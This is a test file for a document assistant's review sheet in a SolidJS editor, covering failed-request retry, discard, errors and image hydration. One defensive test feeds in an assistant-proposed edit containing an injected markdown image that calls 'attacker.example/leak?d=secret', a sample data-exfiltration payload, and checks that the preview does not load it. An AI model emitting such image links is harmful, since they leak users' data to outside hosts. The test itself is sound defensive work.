import {
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
  within,
} from "@solidjs/testing-library"
import { QueryClient, QueryClientProvider } from "@tanstack/solid-query"
import { createSignal, flush, Show } from "solid-js"
import { afterEach, describe, expect, it, vi } from "vitest"
import type { User } from "firebase/auth"
import type { DocumentAssistantContext } from "@/lib/documentAssistant"
import { useDocumentAssistant } from "@/hooks/useDocumentAssistant"
import DocumentAssistantSheet, {
  type DocumentAssistantReviewVariant,
} from "./DocumentAssistantSheet"

const user: User = {
  uid: "test-user",
  email: "test@example.com",
  emailVerified: true,
  displayName: "Test User",
  photoURL: null,
  phoneNumber: null,
  providerId: "firebase",
  providerData: [],
  isAnonymous: false,
  metadata: {},
  refreshToken: "",
  tenantId: null,
  delete: async () => {},
  getIdToken: async () => "test-token",
  getIdTokenResult: async () => ({
    token: "test-token",
    claims: {},
    authTime: "",
    issuedAtTime: "",
    expirationTime: "",
    signInProvider: "password",
    signInSecondFactor: null,
  }),
  reload: async () => {},
  toJSON: () => ({ uid: "test-user" }),
}

const mocks = vi.hoisted(() => ({ request: vi.fn() }))
vi.mock("@/api/documentAssistant", () => ({
  requestDocumentAssistant: mocks.request,
}))
vi.mock("@/lib/errors", () => ({
  notifyError: () => ({ message: "Couldn't edit the document. Try again." }),
}))
vi.mock("@/hooks/useArtifactViewer", () => ({
  useArtifactViewer: () => ({ viewArtifact: vi.fn() }),
}))
vi.mock("@/hooks/useMemoryViewer", () => ({
  useMemoryViewer: () => ({ viewMemory: vi.fn() }),
}))
vi.mock("@/hooks/useSubjectViewer", () => ({
  useSubjectViewer: () => ({ viewSubjectById: vi.fn() }),
}))

afterEach(() => {
  cleanup()
  mocks.request.mockReset()
})

const mountAssistant = (
  initialInstruction = "Fix the first sentence",
  reviewError = "",
  variants: DocumentAssistantReviewVariant[] = [],
  resolveImage?: (href: string) => string | undefined
) => {
  const client = new QueryClient({
    defaultOptions: { mutations: { retry: false } },
  })
  const Parent = () => {
    const [open, setOpen] = createSignal(true)
    const [instruction, setInstruction] = createSignal(initialInstruction)
    const [scope, setScope] = createSignal("file-1")
    const assistant = useDocumentAssistant({
      scopeKey: scope,
      captureContext: () =>
        ({
          user,
          scopeKey: scope(),
          artifactId: scope(),
          agentId: "agent-1",
          kgID: "kg-1",
          revision: 1,
          title: "Document",
          snapshot: {
            serializedMarkdown: "Original",
            documentJSON: {
              type: "doc",
              content: [
                {
                  type: "paragraph",
                  content: [{ type: "text", text: "Original" }],
                },
              ],
            },
            fingerprint: "original",
            blocks: [],
            selection: { from: 1, to: 1, text: "", blockIds: [] },
          },
        }) as DocumentAssistantContext,
    })
    return (
      <>
        <button onClick={() => setOpen(true)}>Reopen assistant</button>
        <button onClick={() => setScope("file-2")}>Switch document</button>
        <button onClick={assistant.reset}>Reset assistant</button>
        <Show when={open()}>
          <DocumentAssistantSheet
            title="Document"
            instruction={instruction()}
            onInstructionChange={setInstruction}
            selectionText=""
            imageHydrationToken={0}
            resolveArtifactImageURL={resolveImage}
            busy={assistant.busy()}
            error={assistant.error() ?? ""}
            failedInstructions={
              assistant.failedInstructions?.() ??
              (assistant.failedInstruction()
                ? [assistant.failedInstruction()!]
                : [])
            }
            failedRequestLimitReached={
              assistant.failedRequestLimitReached?.() ?? false
            }
            onDiscardFailedInstruction={(value) =>
              assistant.discardFailedInstruction?.(value)
            }
            onReturnInstruction={(value) =>
              instruction().trim()
                ? assistant.keepFailedInstruction(value.trim())
                : setInstruction(value)
            }
            messages={assistant.messages()}
            variants={variants}
            selectedVariantId={variants[0]?.id ?? ""}
            reviewError={reviewError}
            reviewNotice=""
            applied={false}
            canUndo={false}
            requestDisabled={false}
            onSelectVariant={() => {}}
            onSubmit={async (value) => !!(await assistant.submit(value))}
            onApply={() => {}}
            onDiscard={() => {}}
            onUndo={() => {}}
            onStop={assistant.stop}
            onClose={() => setOpen(false)}
          />
        </Show>
      </>
    )
  }
  render(() => (
    <QueryClientProvider client={client}>
      <Parent />
    </QueryClientProvider>
  ))
  flush()
  return client
}

describe("document assistant failed request recovery", () => {
  it("shows a request while it runs, and keeps a stopped one beside new words", async () => {
    mocks.request.mockImplementationOnce(
      ({ signal }: { signal: AbortSignal }) =>
        new Promise((_, reject) => {
          signal.addEventListener("abort", () => reject(signal.reason))
        })
    )
    const client = mountAssistant()
    fireEvent.click(
      screen.getByRole("button", { name: "Send editing request" })
    )
    flush()
    await waitFor(() =>
      expect(
        within(screen.getByRole("log")).getByText("Fix the first sentence")
      ).toBeVisible()
    )
    fireEvent.input(screen.getByRole("textbox"), {
      target: { value: "Something new" },
    })
    flush()
    fireEvent.click(
      screen.getByRole("button", { name: "Stop editing request" })
    )
    expect(await screen.findByRole("button", { name: "Retry" })).toBeVisible()
    expect(screen.getAllByText("Fix the first sentence")).toHaveLength(1)
    expect(screen.getByRole("textbox")).toHaveValue("Something new")
    client.clear()
  })
  it("retains the failed prompt beside a new draft across close and reopen, and retries only that prompt", async () => {
    let rejectRequest!: (cause: Error) => void
    mocks.request.mockImplementationOnce(
      () =>
        new Promise<string>((_resolve, reject) => {
          rejectRequest = reject
        })
    )
    mocks.request.mockResolvedValueOnce(
      JSON.stringify({ type: "answer", message: "Done" })
    )
    const client = mountAssistant()
    fireEvent.click(
      screen.getByRole("button", { name: "Send editing request" })
    )
    flush()
    await waitFor(() => expect(mocks.request).toHaveBeenCalledTimes(1))
    fireEvent.input(
      screen.getByRole("textbox", { name: "Document editing instructions" }),
      { target: { value: "Then shorten the conclusion" } }
    )
    flush()
    rejectRequest(new Error("provider failure"))
    expect(await screen.findByRole("button", { name: "Retry" })).toBeVisible()
    expect(screen.getByText("Fix the first sentence")).toBeVisible()
    expect(screen.getByRole("textbox")).toHaveValue(
      "Then shorten the conclusion"
    )
    fireEvent.click(
      screen.getAllByRole("button", { name: "Close document assistant" })[1]!
    )
    flush()
    expect(screen.queryByRole("dialog")).not.toBeInTheDocument()
    fireEvent.click(screen.getByRole("button", { name: "Reopen assistant" }))
    flush()
    expect(screen.getByText("Fix the first sentence")).toBeVisible()
    expect(screen.getByRole("textbox")).toHaveValue(
      "Then shorten the conclusion"
    )
    fireEvent.click(screen.getByRole("button", { name: "Retry" }))
    flush()
    await waitFor(() =>
      expect(
        screen.queryByRole("button", { name: "Retry" })
      ).not.toBeInTheDocument()
    )
    expect(mocks.request).toHaveBeenCalledTimes(2)
    expect(JSON.parse(mocks.request.mock.calls[1]![0].prompt).instruction).toBe(
      "Fix the first sentence"
    )
    expect(screen.getByRole("textbox")).toHaveValue(
      "Then shorten the conclusion"
    )
    fireEvent.click(
      screen.getAllByRole("button", { name: "Close document assistant" })[1]!
    )
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Switch document" }))
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Reopen assistant" }))
    flush()
    expect(screen.queryByText("Fix the first sentence")).not.toBeInTheDocument()
    client.clear()
  })
  it("retains two failed submitted requests through drafting, reopening, retry and scope change", async () => {
    const rejections: Array<(cause: Error) => void> = []
    mocks.request.mockImplementation(
      () => new Promise<string>((_resolve, reject) => rejections.push(reject))
    )
    const client = mountAssistant("Request A")
    const composer = () =>
      screen.getByRole("textbox", { name: "Document editing instructions" })
    const submit = () =>
      fireEvent.click(
        screen.getByRole("button", { name: "Send editing request" })
      )
    flush()
    submit()
    await waitFor(() => expect(rejections).toHaveLength(1))
    fireEvent.input(composer(), { target: { value: "Request B" } })
    flush()
    rejections[0]!(new Error("first failure"))
    await waitFor(() =>
      expect(screen.getAllByRole("button", { name: "Retry" })).toHaveLength(1)
    )
    expect(screen.getByText("Request A")).toBeVisible()
    // A user can send the next request in a later event-loop turn.
    await new Promise<void>((resolve) => setTimeout(resolve, 0))
    submit()
    await waitFor(() => expect(rejections).toHaveLength(2))
    fireEvent.input(composer(), { target: { value: "Draft C" } })
    flush()
    rejections[1]!(new Error("second failure"))
    await waitFor(() =>
      expect(screen.getAllByRole("button", { name: "Retry" })).toHaveLength(2)
    )
    expect(screen.getByText("Request B")).toBeVisible()
    expect(screen.getByText("Request A")).toBeVisible()
    expect(composer()).toHaveValue("Draft C")
    fireEvent.click(
      screen.getAllByRole("button", { name: "Close document assistant" })[1]!
    )
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Reopen assistant" }))
    flush()
    expect(screen.getByText("Request A")).toBeVisible()
    expect(screen.getByText("Request B")).toBeVisible()
    expect(composer()).toHaveValue("Draft C")
    mocks.request.mockResolvedValueOnce(
      JSON.stringify({ type: "answer", message: "Retried A" })
    )
    const failedA = screen.getByText("Request A").parentElement!
    fireEvent.click(within(failedA).getByRole("button", { name: "Retry" }))
    flush()
    await waitFor(() => expect(failedA).not.toBeInTheDocument())
    expect(screen.getAllByRole("button", { name: "Retry" })).toHaveLength(1)
    expect(screen.getByText("Request B")).toBeVisible()
    expect(JSON.parse(mocks.request.mock.calls[2]![0].prompt).instruction).toBe(
      "Request A"
    )
    expect(composer()).toHaveValue("Draft C")
    fireEvent.click(
      screen.getAllByRole("button", { name: "Close document assistant" })[1]!
    )
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Switch document" }))
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Reopen assistant" }))
    flush()
    expect(
      screen.queryByRole("button", { name: "Retry" })
    ).not.toBeInTheDocument()
    expect(screen.queryByText("Request B")).not.toBeInTheDocument()
    client.clear()
  })

  it("keeps every failed prompt at capacity and requires explicit discard before another submission", async () => {
    mocks.request.mockRejectedValue(new Error("provider failure"))
    const client = mountAssistant("Failed 1")
    const composer = () =>
      screen.getByRole("textbox", { name: "Document editing instructions" })
    for (let index = 1; index <= 8; index += 1) {
      fireEvent.input(composer(), { target: { value: `Failed ${index}` } })
      flush()
      fireEvent.click(
        screen.getByRole("button", { name: "Send editing request" })
      )
      flush()
      await waitFor(() =>
        expect(screen.getByText(`Failed ${index}`)).toBeVisible()
      )
      await new Promise<void>((resolve) => setTimeout(resolve, 0))
    }
    expect(screen.getAllByRole("button", { name: "Retry" })).toHaveLength(8)
    fireEvent.input(composer(), { target: { value: "Unsent ninth request" } })
    flush()
    const send = screen.getByRole("button", { name: "Send editing request" })
    expect(send).toBeDisabled()
    fireEvent.click(send)
    flush()
    expect(mocks.request).toHaveBeenCalledTimes(8)
    for (let index = 1; index <= 8; index += 1)
      expect(screen.getByText(`Failed ${index}`)).toBeVisible()
    const first = screen.getByText("Failed 1").parentElement!
    fireEvent.click(
      within(first).getByRole("button", { name: "Discard request" })
    )
    flush()
    expect(screen.queryByText("Failed 1")).not.toBeInTheDocument()
    expect(screen.getAllByRole("button", { name: "Retry" })).toHaveLength(7)
    expect(send).toBeEnabled()
    expect(composer()).toHaveValue("Unsent ninth request")
    fireEvent.click(
      screen.getAllByRole("button", { name: "Close document assistant" })[1]!
    )
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Reset assistant" }))
    flush()
    fireEvent.click(screen.getByRole("button", { name: "Reopen assistant" }))
    flush()
    expect(
      screen.queryByRole("button", { name: "Retry" })
    ).not.toBeInTheDocument()
    expect(composer()).toHaveValue("Unsent ninth request")
    client.clear()
  })
})

it("shows the retained review error alongside a failed follow-up request", async () => {
  mocks.request.mockRejectedValueOnce(new Error("provider failure"))
  const client = mountAssistant(
    "Try again",
    "The document changed after this proposal."
  )
  fireEvent.click(screen.getByRole("button", { name: "Send editing request" }))
  flush()
  await waitFor(() =>
    expect(
      screen.getByText("Couldn't edit the document. Try again.")
    ).toBeVisible()
  )
  expect(
    screen.getByText("The document changed after this proposal.")
  ).toBeVisible()
  expect(screen.getAllByRole("alert")).toHaveLength(2)
  client.clear()
})

it("does not load an external image while reviewing a proposal", () => {
  const client = mountAssistant("", "", [
    {
      id: "proposal-1",
      title: "Suggested edit",
      summary: "",
      prepared: {
        id: "proposal-1",
        beforeHTML: "<p>Before</p>",
        afterHTML:
          '<figure data-markdown-image="true"><img src="https://attacker.example/leak?d=secret" data-markdown-src="https://attacker.example/leak?d=secret" alt="Injected"></figure>',
        beforeMarkdown: "Before",
        afterMarkdown: "![Injected](https://attacker.example/leak?d=secret)",
        changes: [],
        changedCharacters: 0,
        affectedBlockCount: 1,
        structuralChange: true,
      },
    },
  ])
  const after = document.querySelector('[data-version="after"] .doc-page')!
  expect(after.querySelector("img[src]")).toBeNull()
  expect(after.textContent).toContain("attacker.example")
  client.clear()
})

it("hydrates only a Ditto-owned image in an assistant preview", async () => {
  const href = "ditto://artifact/main/image-1"
  const client = mountAssistant(
    "",
    "",
    [
      {
        id: "proposal-2",
        title: "Suggested edit",
        summary: "",
        prepared: {
          id: "proposal-2",
          beforeHTML: "<p>Before</p>",
          afterHTML: `<figure data-markdown-image="true"><img src="${href}" data-markdown-src="${href}" alt="Chart"></figure>`,
          beforeMarkdown: "Before",
          afterMarkdown: `![Chart](${href})`,
          changes: [],
          changedCharacters: 0,
          affectedBlockCount: 1,
          structuralChange: true,
        },
      },
    ],
    (source) =>
      source === href ? "https://cdn.example.test/chart.png" : undefined
  )
  const image = document.querySelector<HTMLImageElement>(
    '[data-version="after"] img[data-markdown-src]'
  )!
  await waitFor(() =>
    expect(image.getAttribute("src")).toBe("https://cdn.example.test/chart.png")
  )
  client.clear()
})

it("focuses the instruction textarea on open when no sheet entrance animation runs", async () => {
  const client = mountAssistant("")
  const textarea = screen.getByRole("textbox")
  await waitFor(() => expect(document.activeElement).toBe(textarea))
  client.clear()
})
